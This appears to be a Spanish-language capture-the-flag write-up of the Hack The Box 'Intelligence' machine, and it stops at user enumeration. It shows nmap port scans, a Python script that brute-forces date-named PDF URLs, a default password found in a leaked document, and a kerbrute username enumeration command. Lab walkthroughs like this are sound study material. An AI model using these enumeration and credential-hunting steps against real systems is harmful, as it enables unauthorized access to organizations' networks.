---
hidden: true
icon: microsoft
---

# Intelligence

{% embed url="https://app.hackthebox.com/machines/Intelligence" %}

{% hint style="warning" %}
**Skills**

*
{% endhint %}

## Reconnaissance

espace de travail&#x20;

```bash
mkdir {nmap,content,scripts,exploit}

ping -c 1 10.129.95.154
```

<figure><img src="../../.gitbook/assets/image (1884).png" alt=""><figcaption></figcaption></figure>

escaneo de peurtos

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 -vvv 10.129.95.154 -oG allPorts
```

<figure><img src="../../.gitbook/assets/image (1885).png" alt=""><figcaption></figcaption></figure>

y la version de los puertos

```bash
nmap -sCV -p53,80,88,135,139,389,445,464,593,636,3268,3269,9389,49667,49691,49692,49711,49725,49744 10.129.95.154 -oN targeted
```

<figure><img src="../../.gitbook/assets/image.png" alt=""><figcaption></figcaption></figure>

vamos a poner en etc hosts

```bash
echo '10.129.95.154 intelligence.htb' >>  /etc/hosts
```

puerto 80 vemos que hay una pagina web con esto&#x20;

<figure><img src="../../.gitbook/assets/image (1886).png" alt=""><figcaption></figcaption></figure>

y dentro hay dos archivos con este formato&#x20;

documents/2020-01-01-upload.pdf

documents/2020-12-15-upload.pdf

lo que es lo mismo a {documents/YEAR-MONTH-DAY-upload.pdf

<figure><img src="../../.gitbook/assets/image (1887).png" alt=""><figcaption></figcaption></figure>

vamos a intentar enumerar para ver si hjay algun arcgivo comprometido&#x20;

vamos a crear un arcgivo years otro month y otro days&#x20;

```bash
seq -w 2000 2026 > years.txt
seq -w 01 12 > months.txt
seq -w 01 31 > days.txt
```

<figure><img src="../../.gitbook/assets/image (1888).png" alt=""><figcaption></figcaption></figure>

paras simplificarlo mejor hacerlo con python hecho esto ahora vamos a crear un script en python&#x20;

```python
import asyncio
import aiohttp
import os
from datetime import datetime, timedelta

BASE_URL = "http://10.129.95.154/documents/{date}-upload.pdf"
OUTPUT_DIR = "downloaded_pdfs"
CONCURRENCY = 20

os.makedirs(OUTPUT_DIR, exist_ok=True)

async def download(session, date, semaphore):
    url = BASE_URL.format(date=date)

    async with semaphore:
        try:
            async with session.get(url, timeout=10) as response:
                if response.status == 200:
                    path = os.path.join(
                        OUTPUT_DIR, f"{date}-upload.pdf"
                    )
                    with open(path, "wb") as file:
                        file.write(await response.read())

                    print(f"[FOUND] {date}")
        except (aiohttp.ClientError, asyncio.TimeoutError) as error:
            print(f"[ERROR] {date}: {error}")

async def main():
    start = datetime(2000, 1, 1)
    end = datetime(2026, 12, 31)
    semaphore = asyncio.Semaphore(CONCURRENCY)

    async with aiohttp.ClientSession() as session:
        tasks = []
        while start <= end:
            date = start.strftime("%Y-%m-%d")
            tasks.append(download(session, date, semaphore))
            start += timedelta(days=1)

        await asyncio.gather(*tasks)

if __name__ == "__main__":
    asyncio.run(main())
```

y encontramos un monton de ficherois pdf asi 100 en total&#x20;

<figure><img src="../../.gitbook/assets/image (1889).png" alt=""><figcaption></figcaption></figure>

y analizando uno por uno no encontramos este 2020-06-04-upload.pdf

con e l contenido siguiente

```bash
Welcome to Intelligence Corp!
Please login using your username and the default password of:
NewIntelligenceCorpUser9876
After logging in please change your password as soon as possible
```

<figure><img src="../../.gitbook/assets/image (1890).png" alt=""><figcaption></figcaption></figure>

tenemos una contraseña&#x20;

* NewIntelligenceCorpUser9876

con kerbrute vamos a enumerar usuarios

```bash
kerbrute userenum --dc 10.129.95.154 -d intelligence.htb /usr/share/wordlists/seclists/Usernames/xato-net-10-million-usernames.txt -t 100
```
